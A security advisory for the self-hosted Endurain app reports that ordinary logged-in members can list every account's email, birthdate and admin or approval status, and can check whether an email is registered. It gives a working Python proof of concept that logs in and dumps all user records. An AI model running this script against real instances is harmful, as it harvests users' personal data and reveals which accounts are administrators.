---
title: 'User endpoints expose every account''s email and admin status'
summary: Any ordinary logged-in member can pull every account's email address in one request, and see which accounts are admins or still waiting for approval.
ghsa: GHSA-73mj-fx3v-9h99
repo: endurain-project/endurain
severity: medium
cwes: [CWE-200]
ecosystem: self-hosted
packages:
  - { name: endurain-project/endurain, affected: '<= 0.20.1', patched: 0.21.0 }
fixes:
  - https://github.com/endurain-project/endurain/pull/864
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: joaovitoriasilva, role: remediation_developer }
timeline:
  - { date: 2026-10-23, event: reported }
  - { date: 2026-10-23, event: triaged }
  - { date: 2026-10-26, event: patched }
  - { date: 2026-11-24, event: released, note: 0.21.0 }
  - { date: 2026-11-24, event: published }
links:
  - { label: 0.21.0 release notes, url: 'https://github.com/endurain-project/endurain/releases/tag/v0.21.0' }
---

## Summary

Every endpoint under `GET /api/v1/users` is gated only on the `users:read` scope, which every regular account is granted at login, and each one returns the full administrative user schema. So any ordinary logged-in user can read every other account's email address, birthdate, city and physical stats, plus the account-status fields meant for admins (whether an account is an admin, active, email-verified, or pending admin approval). `GET /api/v1/users/email/{email}` also works as an account-existence check keyed on an email address.

## Proof of concept

Stock deployment, default seeded `admin`/`admin`, one ordinary member created (self sign-up or admin-created). As that member:

```python
import urllib.request, urllib.parse, json
B = "http://HOST/api/v1"
def login(u, p):
    d = urllib.parse.urlencode({"username": u, "password": p}).encode()
    r = urllib.request.Request(B + "/auth/login", d, {"X-Client-Type": "mobile"})
    return json.load(urllib.request.urlopen(r))["access_token"]
def get(path, tok):
    r = urllib.request.Request(B + path, headers={"Authorization": "Bearer " + tok, "X-Client-Type": "mobile"})
    return json.load(urllib.request.urlopen(r))
tok = login("member", "MemberPass123")                       # an ordinary account
for u in get("/users?page_number=1&num_records=1000", tok)["records"]:
    print(u["username"], u["email"], u["access_type"], u["pending_admin_approval"])
print(get("/users/email/" + urllib.parse.quote("admin@endurain.com"), tok))
```

The list returns every account's email and `access_type` (`admin`/`regular`); the email lookup returns the matching account's full record, or 404 when no account has that email.

## Impact

A single regular member can harvest every user's email address in one request, learn which accounts are administrators and which are pending approval, and confirm whether any given email has an account. In a multi-user instance this discloses personal data and administrative metadata to people who should only see what the follow/visibility model exposes. Writes are unaffected - cross-user modification still requires the admin-only `users:write` scope. A fix would return a trimmed public view (no email, no account-status fields) to callers who are neither the subject nor an administrator.
